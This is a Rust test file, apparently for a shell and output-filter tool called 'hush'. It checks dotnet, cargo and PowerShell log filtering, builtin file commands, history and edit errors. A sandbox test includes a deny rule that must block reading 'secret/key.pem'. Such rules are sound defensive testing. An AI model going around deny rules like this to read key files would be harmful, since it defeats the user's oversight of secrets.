    let dn_raw = "Reconciler.cs(10,13): warning CS0219: unused1\nReconciler.cs(11,13): warning CS0219: unused2\nCase 1: ok\nCase 2: ok\nFAIL: overdraft -> Expected InvalidOperationException\nTotal: 4, Passed: 2, Failed: 2\n";
    let dn_in = JsFilterInput {
        cmd: "dotnet run --project csharp/LedgerBench.csproj".into(),
        stdout: dn_raw.into(),
        stderr: String::new(),
        combined: dn_raw.into(),
        lines: dn_raw.lines().map(str::to_string).collect(),
        cwd: dir.display().to_string(),
        exit_code: 1,
        duration_ms: 20,
        builtin: false,
        max_chars: 9216,
    };
    let dn_out = run_js_filters(&dn_in, &dir).unwrap();
    assert_eq!(dn_out.filter_name, "dotnet.js");
    assert!(dn_out.text.contains("warning CS0219 x 2"), "missing aggregated warning:\n{}", dn_out.text);
    assert!(dn_out.text.contains("Case 1: ok"), "dotnet run exit!=0 must keep normal stdout:\n{}", dn_out.text);
    assert!(dn_out.text.contains("FAIL: overdraft"), "missing FAIL line:\n{}", dn_out.text);

    // dotnet run with exit=0 must keep all program stdout lines (not slice to last 5)
    let dn_ok_raw = "Determining projects to restore...\nProgram.cs(5,9): warning CS0219: unused\nProbe 1: ok\nProbe 2: ok\nProbe 3: ok\nProbe 4: ok\nProbe 5: ok\nProbe 6: ok\nProbe 7: ok\n";
    let dn_ok_in = JsFilterInput {
        cmd: "dotnet run --project _scratch/scratch.csproj -c Debug".into(),
        stdout: dn_ok_raw.into(),
        stderr: String::new(),
        combined: dn_ok_raw.into(),
        lines: dn_ok_raw.lines().map(str::to_string).collect(),
        cwd: dir.display().to_string(),
        exit_code: 0,
        duration_ms: 20,
        builtin: false,
        max_chars: 9216,
    };
    let dn_ok_out = run_js_filters(&dn_ok_in, &dir).unwrap();
    assert_eq!(dn_ok_out.filter_name, "dotnet.js");
    assert!(dn_ok_out.text.contains("Probe 1: ok"), "dotnet run exit=0 must keep early stdout:\n{}", dn_ok_out.text);
    assert!(dn_ok_out.text.contains("Probe 7: ok"), "dotnet run exit=0 must keep trailing stdout:\n{}", dn_ok_out.text);
    assert!(dn_ok_out.text.contains("warning CS0219 x 1"), "missing aggregated warning:\n{}", dn_ok_out.text);
    assert!(!dn_ok_out.text.contains("Determining projects to restore"), "should strip restore noise:\n{}", dn_ok_out.text);

    // dotnet test failure must preserve NUnit `But was:` (after: 4) and >50 failure lines within max_chars
    let mut dn_test_raw = String::new();
    for i in 1..=15 {
        dn_test_raw.push_str(&format!(
            "  已通过 OkTest_{i} [1 ms]\n  失败 FailTest_{i} [2 ms]\n  错误消息:\n     Expected: True\n  But was:  False (case {i})\n\n"
        ));
    }
    dn_test_raw.push_str("失败! - 失败: 15，通过: 15，总计: 30\n");
    let dn_test_in = JsFilterInput {
        cmd: "dotnet test Foo.Tests.csproj -c Debug".into(),
        stdout: dn_test_raw.clone(),
        stderr: String::new(),
        combined: dn_test_raw.clone(),
        lines: dn_test_raw.lines().map(str::to_string).collect(),
        cwd: dir.display().to_string(),
        exit_code: 1,
        duration_ms: 50,
        builtin: false,
        max_chars: 20480,
    };
    let dn_test_out = run_js_filters(&dn_test_in, &dir).unwrap();
    assert_eq!(dn_test_out.filter_name, "dotnet.js");
    assert!(dn_test_out.text.contains("But was:  False (case 15)"), "missing 15th failure But was:\n{}", dn_test_out.text);
    assert!(!dn_test_out.text.contains("已通过 OkTest_1"), "should not pull preceding passing test line:\n{}", dn_test_out.text);

    // Windows which_cmd must prefer PATHEXT (.cmd/.exe) over extensionless POSIX npm shims
    #[cfg(windows)]
    {
        let shim_dir = dir.join("npm_shims");
        fs::create_dir_all(&shim_dir).unwrap();
        fs::write(shim_dir.join("fakecli"), "#!/bin/sh\necho posix\n").unwrap();
        fs::write(shim_dir.join("fakecli.cmd"), "@echo off\r\necho win_cmd\r\n").unwrap();
        let old_path = std::env::var_os("PATH");
        let mut new_path = std::ffi::OsString::from(&shim_dir);
        if let Some(ref p) = old_path {
            new_path.push(";");
            new_path.push(p);
        }
        std::env::set_var("PATH", &new_path);
        let resolved = hush::fs_ops::which_cmd("fakecli");
        match old_path {
            Some(p) => std::env::set_var("PATH", p),
            None => std::env::remove_var("PATH"),
        }
        let resolved = resolved.expect("fakecli should resolve on Windows");
        assert!(
            resolved.to_string_lossy().to_ascii_lowercase().ends_with("fakecli.cmd"),
            "expected fakecli.cmd instead of extensionless POSIX shim, got: {}",
            resolved.display()
        );
    }

    // GNU bundled flags & multi-path compatibility for ls / tree / find / grep
    fs::create_dir_all(dir.join("d1/sub")).unwrap();
    fs::create_dir_all(dir.join("d2/skip")).unwrap();
    fs::write(dir.join("d1/sub/a.rs"), "pub fn target_word() {}\npub fn target_word_extra() {}\n").unwrap();
    fs::write(dir.join("d2/b.rs"), "pub fn target_word() {}\n").unwrap();
    fs::write(dir.join("d2/skip/c.rs"), "pub fn target_word() {}\n").unwrap();
    let gctx = ctx_for(&dir);

    let (ls_out, _) = hush::shell::exec_builtin_command(
        &gctx, "ls", &["-laR".into(), "d1".into(), "d2".into()], &[], false
    ).unwrap().unwrap();
    assert!(ls_out.contains("=== d1 ==="), "ls multi-dir missing d1:\n{}", ls_out);

    // Implicit fallback: --help and -h alias to help
    let (h1, _) = hush::shell::exec_builtin_command(&gctx, "--help", &[], &[], false).unwrap().unwrap();
    let (h2, _) = hush::shell::exec_builtin_command(&gctx, "-h", &[], &[], false).unwrap().unwrap();
    assert!(h1.contains("hush") && h2.contains("hush"), "implicit --help/-h fallback failed");

    // User sandbox config (~/.hush/config.json): allow_dirs ($TEMP + custom), allow_all, and deny_dirs precedence
    let ws = dir.join("sb_ws");
    let sibling = dir.join("sb_sibling");
    let secret = ws.join("secret");
    fs::create_dir_all(&secret).unwrap();
    fs::create_dir_all(&sibling).unwrap();

    // Default config allows workspace + $TEMP (for non-temp workspaces), blocks sibling outside root
    let def_cfg = hush::sandbox::parse_user_sandbox_config(hush::sandbox::DEFAULT_USER_CONFIG_JSON).unwrap();
    assert!(!def_cfg.deny_dirs.is_empty(), "default config must include system/sensitive deny_dirs");
    let def_pol = hush::sandbox::SandboxPolicy::from_root(ws.clone(), &def_cfg);
    assert!(def_pol.validate(&ws.join("a.txt")).is_ok(), "workspace path must be allowed");
    assert!(def_pol.validate(&sibling.join("b.txt")).is_err(), "sibling should be blocked under default config");
    let non_temp_ws = std::env::current_dir().unwrap();
    let non_temp_pol = hush::sandbox::SandboxPolicy::from_root(non_temp_ws, &def_cfg);
    assert!(non_temp_pol.validate(&std::env::temp_dir().join("hush_probe.log")).is_ok(), "$TEMP must be allowed by default for non-temp workspaces");

    // Custom allow_dirs + deny_dirs (deny_dirs overrides allow_all AND root!)
    let custom_json = serde_json::json!({
        "sandbox": {
            "allow_all": true,
            "allow_dirs": ["$TEMP", sibling.display().to_string()],
            "deny_dirs": [secret.display().to_string()]
        }
    }).to_string();
    let custom_cfg = hush::sandbox::parse_user_sandbox_config(&custom_json).unwrap();
    let custom_pol = hush::sandbox::SandboxPolicy::from_root(ws.clone(), &custom_cfg);
    assert!(custom_pol.validate(&sibling.join("b.txt")).is_ok(), "allow_all/allow_dirs should allow sibling");
    let denied_err = custom_pol.validate(&secret.join("key.pem")).unwrap_err();
    assert_eq!(denied_err.code, "SANDBOX_VIOLATION");
    assert!(denied_err.message.contains("deny_dirs"), "expected deny_dirs error, got: {}", denied_err.message);

    // Malformed JSON returns Err (caller falls back to strict default)
    assert!(hush::sandbox::parse_user_sandbox_config("{not json").is_err());

    // Token-aware compact_cmd_label_argv (max 40 chars, never splits mid-token except >40 first arg)
    let short = hush::shell::compact_cmd_label_argv(&["git".into(), "status".into(), "--short".into()], 40);
    assert_eq!(short, "git status --short");
    let multi = hush::shell::compact_cmd_label_argv(
        &["git".into(), "add".into(), "Cargo.toml".into(), "Cargo.lock".into(), "filters/dotnet.js".into(), "tests/core_tests.rs".into()],
        40,
    );
    assert_eq!(multi, "git add Cargo.toml Cargo.lock ...");
    assert!(multi.chars().count() <= 40);
    let long_first = hush::shell::compact_cmd_label_argv(
        &["C:\\very\\long\\custom\\directory\\path\\my-super-long-tool.exe".into(), "--version".into()],
        40,
    );
    assert_eq!(long_first.chars().count(), 40);
    assert!(long_first.ends_with("..."));

    // Piped/redirected grep, head, tail must emit raw lines (no @@ headers or implicit line numbers)
    fs::write(dir.join("pipe_sample.txt"), "alpha\nbeta\ngamma\ndelta\n").unwrap();
    let pipe_grep_wc = hush::shell::exec_direct_argv(
        &gctx,
        &["echo".into(), "你好世界".into(), "|".into(), "grep".into(), "你好".into(), "|".into(), "wc".into(), "-l".into()],
        false, None, &HashMap::new(), None, None,
    ).unwrap();
    assert_eq!(pipe_grep_wc.steps[0].stdout.trim(), "1", "echo | grep | wc -l must be 1");

    let redir_grep = hush::shell::exec_direct_argv(
        &gctx,
        &["echo".into(), "你好世界".into(), "|".into(), "grep".into(), "你好".into(), ">".into(), "tmp_pipe.txt".into()],
        false, None, &HashMap::new(), None, None,
    ).unwrap();
    assert_eq!(redir_grep.exit_code, 0);
    assert_eq!(fs::read_to_string(dir.join("tmp_pipe.txt")).unwrap(), "你好世界\n");

    let redir_grep_n = hush::shell::exec_direct_argv(
        &gctx,
        &["echo".into(), "你好世界".into(), "|".into(), "grep".into(), "-n".into(), "你好".into(), ">".into(), "tmp_pipe_n.txt".into()],
        false, None, &HashMap::new(), None, None,
    ).unwrap();
    assert_eq!(redir_grep_n.exit_code, 0);
    assert_eq!(fs::read_to_string(dir.join("tmp_pipe_n.txt")).unwrap(), "1:你好世界\n");

    let pipe_head_wc = hush::shell::exec_direct_argv(
        &gctx,
        &["head".into(), "-n".into(), "3".into(), "pipe_sample.txt".into(), "|".into(), "wc".into(), "-l".into()],
        false, None, &HashMap::new(), None, None,
    ).unwrap();
    assert_eq!(pipe_head_wc.steps[0].stdout.trim(), "3", "head -n 3 | wc -l must be 3");

    let pipe_file_grep = hush::shell::exec_direct_argv(
        &gctx,
        &["grep".into(), "beta".into(), "pipe_sample.txt".into(), ">".into(), "tmp_fgrep.txt".into()],
        false, None, &HashMap::new(), None, None,
    ).unwrap();
    assert_eq!(pipe_file_grep.exit_code, 0);
    assert_eq!(fs::read_to_string(dir.join("tmp_fgrep.txt")).unwrap(), "beta\n");

    let pipe_zero_grep = hush::shell::exec_direct_argv(
        &gctx,
        &["grep".into(), "NO_SUCH_LINE".into(), "pipe_sample.txt".into(), "|".into(), "wc".into(), "-l".into()],
        false, None, &HashMap::new(), None, None,
    ).unwrap();
    assert_eq!(pipe_zero_grep.steps[0].stdout.trim(), "0", "0-match piped grep | wc -l must be 0");
    assert!(ls_out.contains("=== d2 ==="), "ls multi-dir missing d2:\n{}", ls_out);
    assert!(ls_out.contains("a.rs"), "ls -R missing nested a.rs:\n{}", ls_out);

    let (tree_out, _) = hush::shell::exec_builtin_command(
        &gctx, "tree", &["-L".into(), "3".into(), "d1".into(), "d2".into()], &[], false
    ).unwrap().unwrap();
    assert!(tree_out.contains("=== d1 ==="), "tree multi-dir missing d1:\n{}", tree_out);
    assert!(tree_out.contains("=== d2 ==="), "tree multi-dir missing d2:\n{}", tree_out);

    let (find_out, _) = hush::shell::exec_builtin_command(
        &gctx, "find",
        &["d1".into(), "d2".into(), "-type".into(), "f".into(), "-not".into(), "-path".into(), "*skip*".into()],
        &[], false
    ).unwrap().unwrap();
    assert!(find_out.contains("a.rs") && find_out.contains("b.rs"), "find multi-path missing files:\n{}", find_out);
    assert!(!find_out.contains("c.rs"), "find -not -path should exclude skip/c.rs:\n{}", find_out);

    let (grep_out, _) = hush::shell::exec_builtin_command(
        &gctx, "grep",
        &["-rnI".into(), "-w".into(), "--include=*.rs".into(), "--exclude-dir=target".into(), "-e".into(), "target_word".into(), "d1".into()],
        &[], false
    ).unwrap().unwrap();
    assert!(grep_out.contains("target_word()"), "grep -rnI -w -e missing match:\n{}", grep_out);
    assert!(!grep_out.contains("target_word_extra"), "grep -w should not match partial word:\n{}", grep_out);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_dotnet_crash_summary_and_history_ergonomics() {
    use hush::denoise::{process_output, OutputRequest};
    let dir = temp_dir("dotnet_crash_hist");
    let mut opts = GlobalOptions::default();
    opts.cwd = dir.display().to_string();
    opts.history_dir = dir.join(".hist").display().to_string();

    // 1. dotnet test host crash preserves crash reason & stack trace (never collapses to "生成失败 0 个错误")
    let crash_raw = "\
NUnit Adapter 4.5.0.0: Test execution started\n\
     1>_VSTestConsole:\n\
         MSB4181: “VSTestTask”任务返回了 false，但未记录错误。\n\
生成失败。\n\
    0 个警告\n\
    0 个错误\n\
\n\
已用时间 00:00:01.25\n\
活动的测试运行已中止。原因: 测试主机进程崩溃\n\
Fatal error. System.AccessViolationException: Attempted to read or write protected memory.\n\
   at Vizra.AlgoPack.Tests.CvdMatchingTests.GetShapeModelContours_ReturnsPoints()\n\
测试运行已中止。\n";
    let res = process_output(OutputRequest {
        command: "dotnet test Vizra.AlgoPack.Tests.csproj --no-build",
        stdout: crash_raw,
        stderr: "",
        cwd: &opts.cwd,
        exit_code: 1,
        duration_ms: 1250,
        builtin: false,
        opts: &opts,
        source_tag: "test",
        record_stats: false,
    });
    assert!(res.text.contains("测试主机进程崩溃"), "must preserve crash reason:\n{}", res.text);
    assert!(res.text.contains("AccessViolationException"), "must preserve crash exception:\n{}", res.text);
    assert!(res.text.contains("GetShapeModelContours_ReturnsPoints"), "must preserve crashing test frame:\n{}", res.text);

    // 2. dotnet test success (--verbosity normal) preserves Chinese test counts
    let ok_raw = "\
  已通过 TestA [< 1 ms]\n\
  已通过 TestB [< 1 ms]\n\
测试运行成功。\n\
测试总数: 622\n\
     通过数: 622\n\
总时间: 13.1691 秒\n\
已成功生成。\n\
    0 个警告\n\
    0 个错误\n\
已用时间 00:00:16.26\n";
    let ok_res = process_output(OutputRequest {
        command: "dotnet test Vizra.AlgoPack.Tests.csproj --verbosity normal",
        stdout: ok_raw,
        stderr: "",
        cwd: &opts.cwd,
        exit_code: 0,
        duration_ms: 16260,
        builtin: false,
        opts: &opts,
        source_tag: "test",
        record_stats: false,
    });
    assert!(ok_res.text.contains("测试总数: 622") && ok_res.text.contains("通过数: 622"), "must preserve test counts:\n{}", ok_res.text);

    // 3. history cat supports `<id> <start>-<end>` and `<id>:<start>-<end>`; history grep supports `<id> <pattern>`
    let hist_dir = dir.join(".hist");
    let (hid, _) = hush::history::save_history_with_id(&hist_dir, "line1\nline2 error foo\nline3\nline4\nline5\n", "dotnet test").unwrap();
    let (cat1, _) = hush::history::run_history_command(&opts, &["cat".into(), hid.clone(), "2-4".into()]).unwrap();
    assert!(cat1.contains("line2 error foo") && cat1.contains("line4") && !cat1.contains("line5"), "positional range failed:\n{}", cat1);
    let (cat2, _) = hush::history::run_history_command(&opts, &["cat".into(), format!("{}:2-3", hid)]).unwrap();
    assert!(cat2.contains("line2 error foo") && cat2.contains("line3") && !cat2.contains("line4"), "inline range failed:\n{}", cat2);
    let (gr_rev, _) = hush::history::run_history_command(&opts, &["grep".into(), hid.clone(), "error".into(), "foo".into()]).unwrap();
    assert!(gr_rev.contains("line2 error foo"), "id-first history grep failed:\n{}", gr_rev);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_edit_nearby_context_dynamic_window_and_high_freq_boilerplate() {
    let dir = temp_dir("edit_nearby_dyn");
    let ctx = ctx_for(&dir);

    // 1. Multi-line old_text (13 lines) mismatch: dynamic window covers full span (not truncated to 10 lines)
    let mut multi = String::new();
    for i in 1..=30 {
        multi.push_str(&format!("fn line_{:02}() {{ let val = {}; }}\n", i, i));
    }
    fs::write(dir.join("multi.rs"), &multi).unwrap();
    let mut bad_multi = String::new();
    for i in 10..=21 {
        bad_multi.push_str(&format!("fn line_{:02}() {{ let val = {}; }}\n", i, i));
    }
    bad_multi.push_str("fn line_22() { let val = WRONG; }\n");
    let err = edit_file_replace(&ctx, "multi.rs", &bad_multi, "replaced", false, None, false, false).unwrap_err();
    let nearby = err.details.as_ref().unwrap()["nearby_context"].as_array().unwrap();
    let lns: Vec<i64> = nearby.iter().map(|v| v["line_number"].as_i64().unwrap()).collect();
    assert!(lns.contains(&10) && lns.contains(&22), "dynamic window should cover full 13-line span L10..L22, got: {:?}", lns);
    assert!(lns.len() <= 24, "dynamic window must respect 24-line cap, got {}", lns.len());

    // 2. High-frequency boilerplate (>25 occurrences) does not hijack anchor away from tail of file
    let mut big = String::new();
    for i in 1..=30 {
        big.push_str(&format!("#[test]\nfn test_case_{:02}() {{\n    let x = {};\n    let _ = fs::remove_dir_all(&dir);\n}}\n\n", i, i));
    }
    fs::write(dir.join("big.rs"), &big).unwrap();
    // Needle near test_case_28 (around line 163), where the unique line has a trailing typo so only boilerplate matches Tier 1
    let tail_needle = "fn test_case_28() { // typo\n    let x = 28;\n    let _ = fs::remove_dir_all(&dir);\n}";
    let err2 = edit_file_replace(&ctx, "big.rs", tail_needle, "replaced", false, None, false, false).unwrap_err();
    let nearby2 = err2.details.as_ref().unwrap()["nearby_context"].as_array().unwrap();
    let texts2: Vec<&str> = nearby2.iter().map(|v| v["text"].as_str().unwrap()).collect();
    assert!(
        texts2.iter().any(|t| t.contains("test_case_28")),
        "should anchor near test_case_28 at tail of file, not test_case_01; got: {:?}",
        texts2
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_decode_process_output_and_history_cat_no_retruncation() {
    // 1. UTF-8 passthrough
    assert_eq!(hush::shell::decode_process_output(b""), "");
    assert_eq!(hush::shell::decode_process_output("正在确定要还原的项目".as_bytes()), "正在确定要还原的项目");

    // 2. Invalid UTF-8 bytes never panic; on Windows CP936 (GBK) decodes Chinese cleanly without U+FFFD
    let gbk_bytes: &[u8] = &[0xD5, 0xFD, 0xD4, 0xDA]; // "正在" in GBK/CP936
    let decoded = hush::shell::decode_process_output(gbk_bytes);
    assert!(!decoded.is_empty());

    // 3. Explicit `history cat` via process_output does not re-truncate or create nested history_id
    let dir = temp_dir("hist_cat_no_nest");
    let mut opts = GlobalOptions::default();
    opts.cwd = dir.display().to_string();
    opts.history_dir = dir.join(".hist").display().to_string();
    opts.max_chars = 120;
    opts.mcp_mode = true;
    let payload: String = (1..=20).map(|i| format!("row_{:02}_0123456789abcdef\n", i)).collect();
    let res = hush::denoise::process_output(hush::denoise::OutputRequest {
        command: "history cat abc123:1-20",
        stdout: &payload,
        stderr: "",
        cwd: &opts.cwd,
        exit_code: 0,
        duration_ms: 1,
        builtin: true,
        opts: &opts,
        source_tag: "mcp",
        record_stats: false,
    });
    assert!(!res.truncated, "explicit history cat must not re-truncate under per-step max_chars");
    assert!(res.history_id.is_empty(), "history cat must not create nested history_id");
    assert!(res.text.contains("row_20_0123456789abcdef"));

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_cargo_and_powershell_filters_preserve_cc_rs_and_msbuild_root_cause() {
    // 1. cargo.js preserves cc-rs ToolNotFound root cause
    let cargo_raw = [
        "   Compiling ring v0.17.14",
        "warning: ring@0.17.14: Compiler family detection failed due to error: ToolNotFound: failed to find tool \"gcc.exe\"",
        "error: failed to run custom build command for `ring v0.17.14`",
        "Caused by:",
        "  process didn't exit successfully",
        "  --- stdout",
        "  cargo:warning=Compiler family detection failed due to error: ToolNotFound: failed to find tool \"gcc.exe\"",
        "  --- stderr",
        "  error occurred in cc-rs: failed to find tool \"gcc.exe\"",
    ]
    .join("\n");
    let cargo_in = JsFilterInput {
        cmd: "cargo check".into(),
        stdout: cargo_raw.clone(),
        stderr: String::new(),
        lines: cargo_raw.lines().map(str::to_string).collect(),
        combined: cargo_raw,
        cwd: "C:\\work\\lsh".into(),
        exit_code: 101,
        duration_ms: 800,
        builtin: false,
        max_chars: 16384,
    };
    let cargo_js = EMBEDDED_JS_FILTERS.iter().find(|(n, _)| *n == "cargo.js").unwrap().1;
    let cargo_res = eval_single_js_filter("cargo.js", cargo_js, &cargo_in, 500).unwrap().unwrap();
    assert!(cargo_res.text.contains("error occurred in cc-rs"), "cargo.js dropped cc-rs root cause:\n{}", cargo_res.text);
    assert!(cargo_res.text.contains("failed to find tool"), "cargo.js dropped ToolNotFound:\n{}", cargo_res.text);

    // 2. powershell.js preserves MSBuild error codes and FAIL markers
    let ps_raw = [
        "== Build ==",
        "Restore complete",
        "Program.cs(12,5): error CS0246: The type or namespace name 'Foo' could not be found",
        "FAIL ControlsTests: expected 2.0",
    ]
    .join("\n");
    let ps_in = JsFilterInput {
        cmd: "powershell -ExecutionPolicy Bypass -File tools/run.ps1".into(),
        stdout: ps_raw.clone(),
        stderr: String::new(),
        lines: ps_raw.lines().map(str::to_string).collect(),
        combined: ps_raw,
        cwd: "C:\\work\\app".into(),
        exit_code: 1,
        duration_ms: 300,
        builtin: false,
        max_chars: 16384,
    };
    let ps_js = EMBEDDED_JS_FILTERS.iter().find(|(n, _)| *n == "powershell.js").unwrap().1;
    let ps_res = eval_single_js_filter("powershell.js", ps_js, &ps_in, 500).unwrap().unwrap();
    assert!(ps_res.text.contains("error CS0246"), "powershell.js dropped CS0246:\n{}", ps_res.text);
    assert!(ps_res.text.contains("FAIL ControlsTests"), "powershell.js dropped FAIL:\n{}", ps_res.text);
}

#[test]
fn test_mixed_encoding_decode_find_pat_with_type_and_batch_edit_all_failures() {
    use hush::error::format_edit_nearby_context;
    use hush::fs_ops::{edit_file_batch_replace, ReplaceEdit};
    use hush::shell::{decode_process_output, exec_direct_argv};

    // 1. Mixed GBK + UTF-8 lines: UTF-8 line must stay intact even when another line has GBK bytes
    let mut mixed = Vec::new();
    mixed.extend_from_slice(&[0xD5, 0xFD, 0xD4, 0xDA, b'\n']); // "正在\n" in GBK
    mixed.extend_from_slice("error CS1503: 参数 1: 无法从“float[]”转换\n".as_bytes());
    let decoded = decode_process_output(&mixed);
    assert!(
        decoded.contains("error CS1503: 参数 1: 无法从“float[]”转换"),
        "UTF-8 line corrupted by earlier GBK line: {}",
        decoded
    );

    // 2. `find -t f "*" sub` treats "*" as pattern and `sub` as path, while `find -t f sub` still works
    let dir = temp_dir("find_pat_and_batch_edit");
    let sub = dir.join("src").join("Vizra.Runtime");
    fs::create_dir_all(&sub).unwrap();
    fs::write(sub.join("Engine.cs"), "class Engine {}\n").unwrap();
    fs::write(sub.join("Ops.cs"), "class Ops {}\n").unwrap();
    fs::write(dir.join("sample.rs"), "fn alpha() {\n    let dup = 1;\n    let dup = 1;\n    let keep = 2;\n}\n").unwrap();

    let mut opts = GlobalOptions::default();
    opts.cwd = dir.display().to_string();
    let ctx = ExecContext::new(opts);

    let res_star = exec_direct_argv(
        &ctx,
        &["find".into(), "-t".into(), "f".into(), "*".into(), "src/Vizra.Runtime".into()],
        false,
        None,
        &HashMap::new(),
        Some(10),
        None,
    )
    .unwrap();
    assert_eq!(res_star.exit_code, 0);
    assert!(res_star.steps[0].stdout.contains("Engine.cs") && res_star.steps[0].stdout.contains("Ops.cs"), "got: {}", res_star.steps[0].stdout);

    let res_dir_only = exec_direct_argv(
        &ctx,
        &["find".into(), "-t".into(), "f".into(), "src/Vizra.Runtime".into()],
        false,
        None,
        &HashMap::new(),
        Some(10),
        None,
    )
    .unwrap();
    assert_eq!(res_dir_only.exit_code, 0);
    assert!(res_dir_only.steps[0].stdout.contains("Engine.cs"), "got: {}", res_dir_only.steps[0].stdout);

    // 3. Batch edit with multiple failures reports all failing indices + nearby lines and rolls back atomically
    let orig = fs::read_to_string(dir.join("sample.rs")).unwrap();
    let batch = [
        ReplaceEdit { old_text: "fn alpha() {\n    let missing = 99;", new_text: "fn alpha() {\n    let missing = 100;", replace_all: false },
        ReplaceEdit { old_text: "let keep = 2;", new_text: "let keep = 3;", replace_all: false },
        ReplaceEdit { old_text: "let dup = 1;", new_text: "let dup = 9;", replace_all: false },
    ];
    let err = edit_file_batch_replace(&ctx, "sample.rs", &batch, None, false, false).unwrap_err();
    assert_eq!(err.message, "2 of 3 edits failed (no changes written)");
    let details = err.details.as_ref().expect("expected details");
    assert_eq!(details["failed_count"], json!(2));
    assert_eq!(details["total_edits"], json!(3));
    let failures = details["failures"].as_array().expect("expected failures array");
    assert_eq!(failures.len(), 2);
    assert_eq!(failures[0]["edit_index"], json!(0));
    assert_eq!(failures[1]["edit_index"], json!(2));
    let rendered = format_edit_nearby_context(&err);
    assert!(rendered.contains("edits[0]: old_text not found"), "got:\n{}", rendered);
    assert!(rendered.contains("nearby lines:"), "got:\n{}", rendered);
    assert!(rendered.contains("edits[2]: old_text matched 2 times"), "got:\n{}", rendered);
    assert_eq!(fs::read_to_string(dir.join("sample.rs")).unwrap(), orig, "file must remain unchanged");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_ctx_map_skips_hidden_and_gitignore_and_reports_symbol_cap() {
    let dir = temp_dir("ctx_map_filter_symcap");
    fs::create_dir_all(dir.join(".opencode")).unwrap();
    fs::create_dir_all(dir.join(".slim").join("deps")).unwrap();
    fs::create_dir_all(dir.join("ignored_gen")).unwrap();
    fs::create_dir_all(dir.join("src")).unwrap();

    fs::write(dir.join(".gitignore"), "# comment\nignored_gen/\n*.gen.rs\n").unwrap();
    fs::write(dir.join(".opencode").join("SKILL.md"), "# Hidden Skill\n").unwrap();
    fs::write(dir.join(".slim").join("deps").join("Vendor.rs"), "pub fn vendor_fn() {}\n").unwrap();
    fs::write(dir.join("ignored_gen").join("Auto.rs"), "pub fn auto_fn() {}\n").unwrap();
    fs::write(dir.join("src").join("skip.gen.rs"), "pub fn skipped_gen() {}\n").unwrap();
    fs::write(
        dir.join("src").join("main.rs"),
        "pub fn f1() {}\npub fn f2() {}\npub fn f3() {}\npub fn f4() {}\npub fn f5() {}\n",
    )
    .unwrap();

    let ctx = ctx_for(&dir);
    let (ctx_out, _) = build_workspace_ctx(&ctx, ".", 2, 100, true).unwrap();
    let map_section = ctx_out.split("[map]").nth(1).expect("expected [map] section in ctx");
    assert!(!ctx_out.contains(".opencode"), "ctx must skip hidden .opencode:\n{}", ctx_out);
    assert!(!ctx_out.contains(".slim"), "ctx must skip hidden .slim:\n{}", ctx_out);
    assert!(!map_section.contains("ignored_gen"), "ctx [map] must skip .gitignore dir:\n{}", map_section);
    assert!(!map_section.contains("skip.gen.rs"), "ctx [map] must skip .gitignore glob:\n{}", map_section);
    assert!(map_section.contains("src/main.rs"), "ctx [map] must include src/main.rs:\n{}", map_section);

    // Explicit hidden file still works when passed directly
    let (explicit_hidden, _) = build_repo_map(&ctx, ".opencode/SKILL.md", 10, 10).unwrap();
    assert!(explicit_hidden.contains("Hidden Skill"), "explicit hidden file must still be mappable:\n{}", explicit_hidden);

    // Single-file symbol truncation notice
    let (capped_text, capped_val) = build_repo_map(&ctx, "src/main.rs", 10, 2).unwrap();
    assert!(
        capped_text.contains("... [capped at 2 of 5 symbols; pass --max-symbols N]"),
        "expected symbol cap notice:\n{}",
        capped_text
    );
    assert_eq!(capped_val["files"][0]["total_symbols"], json!(5));
    assert_eq!(capped_val["files"][0]["symbols_truncated"], json!(true));

    // Code files are prioritized ahead of alphabetically earlier markdown docs
    fs::create_dir_all(dir.join("Documents")).unwrap();
    fs::write(dir.join("AGENTS.md"), "# Agent Guide\n").unwrap();
    fs::write(dir.join("Documents").join("Design.md"), "# Design Doc\n").unwrap();
    let (prioritized_map, _) = build_repo_map(&ctx, ".", 1, 8).unwrap();
    assert!(
        prioritized_map.contains("src/main.rs") && !prioritized_map.contains("AGENTS.md") && !prioritized_map.contains("Design.md"),
        "expected code file to precede markdown docs when capped:\n{}",
        prioritized_map
    );
    // Docs-only directory still maps markdown files normally
    let (docs_map, _) = build_repo_map(&ctx, "Documents", 10, 8).unwrap();
    assert!(docs_map.contains("Design.md") && docs_map.contains("Design Doc"), "got:\n{}", docs_map);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn grep_and_find_skip_hidden_and_gitignore_unless_all_or_explicit() {
    let dir = temp_dir("grep_find_hidden_gitignore");
    fs::create_dir_all(dir.join(".slim").join("clonedeps")).unwrap();
    fs::create_dir_all(dir.join("ignored_dir")).unwrap();
    fs::create_dir_all(dir.join("src")).unwrap();
    fs::write(dir.join(".gitignore"), "ignored_dir/\n*.gen.cs\n").unwrap();
    fs::write(dir.join(".slim").join("clonedeps").join("QuickInfo.cs"), "public class QuickInfoNeedle {}\n").unwrap();
    fs::write(dir.join("ignored_dir").join("Ignored.cs"), "public class QuickInfoNeedle {}\n").unwrap();
    fs::write(dir.join("src").join("Auto.gen.cs"), "public class QuickInfoNeedle {}\n").unwrap();
    fs::write(dir.join("src").join("App.cs"), "public class QuickInfoNeedle {}\n").unwrap();

    let ctx = ctx_for(&dir);
    let run_argv = |argv: &[&str]| -> String {
        let owned: Vec<String> = argv.iter().map(|s| (*s).to_string()).collect();
        let res = hush::shell::exec_direct_argv(&ctx, &owned, false, None, &HashMap::new(), Some(10), None).unwrap();
        assert_eq!(res.exit_code, 0);
        res.steps[0].stdout.clone()
    };

    // Default grep skips .slim, ignored_dir, and *.gen.cs
    let mut gopts = GrepOptions::default();
    gopts.pattern = "QuickInfoNeedle".into();
    let (grep_default, _) = grep_search(&ctx, &gopts).unwrap();
    assert!(grep_default.contains("src/App.cs"), "expected src/App.cs:\n{}", grep_default);
    assert!(!grep_default.contains(".slim"), "grep must skip hidden .slim:\n{}", grep_default);
    assert!(!grep_default.contains("ignored_dir"), "grep must skip .gitignore dir:\n{}", grep_default);
    assert!(!grep_default.contains("Auto.gen.cs"), "grep must skip .gitignore glob:\n{}", grep_default);

    // grep -a includes hidden & .gitignore entries
    let grep_all = run_argv(&["grep", "-a", "QuickInfoNeedle"]);
    assert!(grep_all.contains(".slim/clonedeps/QuickInfo.cs"), "grep -a must include .slim:\n{}", grep_all);
